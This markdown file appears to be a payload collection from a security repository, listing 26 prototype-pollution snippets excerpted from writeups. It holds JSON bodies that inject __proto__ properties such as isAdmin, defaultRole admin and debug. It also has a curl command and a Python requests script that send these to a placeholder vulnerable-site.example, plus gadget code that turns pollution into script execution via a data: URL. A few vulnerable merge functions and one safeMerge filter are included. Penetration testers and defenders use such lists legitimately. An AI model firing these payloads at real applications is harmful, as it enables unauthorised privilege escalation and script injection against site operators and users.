# Payloads — prototype-pollution

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
"__proto__": {
  "isAdmin": true
}
```

## 2. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/submit HTTP/1.1
Host: vulnerable-site.example
Content-Type: application/json
{
  "username": "test",
  "data": {}
}
```

## 3. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "__proto__": {
    "isAdmin": true
  }
}
```

## 4. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X POST https://vulnerable-site.example/api/submit \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"isAdmin": true}}'
```

## 5. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "settings": {
    "__proto__": {
      "debug": true
    }
  }
}
```

## 6. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
url = "https://vulnerable-site.example/api/submit"
headers = {"Content-Type": "application/json"}
payload = {
    "__proto__": {
        "isAdmin": True
    }
}
response = requests.post(url, json=payload, headers=headers)
print(f"[+] Status Code: {response.status_code}")
print(f"[+] Response Body:\n{response.text}")
```

## 7. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
const safeMerge = (target, source) => {
  for (let key in source) {
    if (["__proto__", "constructor", "prototype"].includes(key)) continue;
    target[key] = source[key];
  }
}
```

## 8. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "options": {
    "__proto__": {
      "defaultRole": "admin"
    }
  }
}
```

## 9. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "__proto__": {
    "toString": "evilCode()"
  }
}
```

## 10. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "__proto__": {
    "fetch": "alert('Hacked')"
  }
}
```

## 11. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
function Person(name) {
  this.name = name;
}
Person.prototype.sayHello = function() {
  console.log("Hello, my name is " + this.name);
};
```

## 12. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
let transport_url = config.transport_url || defaults.transport_url;
let script = document.createElement('script');
script.src = `${transport_url}/example.js`;
document.body.appendChild(script)
```

## 13. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
let transport_url = config.transport_url || defaults.transport_url; // Now `transport_url` is "data:,alert(1);//"
let script = document.createElement('script');
script.src = `${transport_url}/example.js`; // "data:,alert(1);//example.js"
document.body.appendChild(script); // Executes alert(1)
```

## 14. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "__proto__": {
    "foo": "bar"
  }
}
```

## 15. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "__proto__": {
    "status": 555
  }
}
```

## 16. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "__proto__": {
    "json spaces": 5
  }
}
```

## 17. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "__proto__": {
    "content-type": "application/json; charset=utf-7",
    "+AGYAbwBv-": "foo"
  }
}
```

## 18. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
function checkAdmin(user) {
    if (user.isAdmin) {
        console.log("User is an admin");
        // Perform admin actions
    } else {
        console.log("User is not an admin");
        // Perform regular user actions
    }
}
```

## 19. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "__proto__": {
    "isAdmin": true
  }
}
```

## 20. Prototype Pollution: The Hidden Danger in JavaScript
- Source: `telegram writeups (verbatim excerpts)`

```
let user = {'name': 'mayank', 'age': 25} 
user.name 
user.name.toString()
user.name.__proto__.toString = ()=>{alert(11111)}
user.name.toString()
```

## 21. Prototype Pollution
- Source: `telegram writeups (verbatim excerpts)`

```
function initRouter(userConfig) {
  const config = Object.assign({}, userConfig);
  const destination = config.redirectOnLoad || '/dashboard';
  if (destination) {
    location.href = destination;
  }
}
initRouter({});  // called with an empty config
```

## 22. Prototype Pollution
- Source: `telegram writeups (verbatim excerpts)`

```
function merge(target, source) {
  for (let key in source) {
    if (typeof source[key] === 'object') {
      merge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
}
```

## 23. Prototype Pollution
- Source: `telegram writeups (verbatim excerpts)`

```
const payload = JSON.parse('{"__proto__": {"evil": "javascript:alert(1)"}}');
console.log(payload.evil);  // line A
const obj = {};
console.log(obj.evil);  // line B
```

## 24. What is prototype pollution?
- Source: `telegram writeups (verbatim excerpts)`

```
{
    existingProperty1: 'foo',
    existingProperty2: 'bar',
    __proto__: {
        evilProperty: 'payload'
    }
}
```

## 25. What is prototype pollution?
- Source: `telegram writeups (verbatim excerpts)`

```
{
    "__proto__": {
        "evilProperty": "payload"
    }
}
```

## 26. What is prototype pollution?
- Source: `telegram writeups (verbatim excerpts)`

```
const objectLiteral = {__proto__: {evilProperty: 'payload'}};
const objectFromJson = JSON.parse('{"__proto__": {"evilProperty": "payload"}}');
objectLiteral.hasOwnProperty('__proto__');     // false
objectFromJson.hasOwnProperty('__proto__');    // true
```
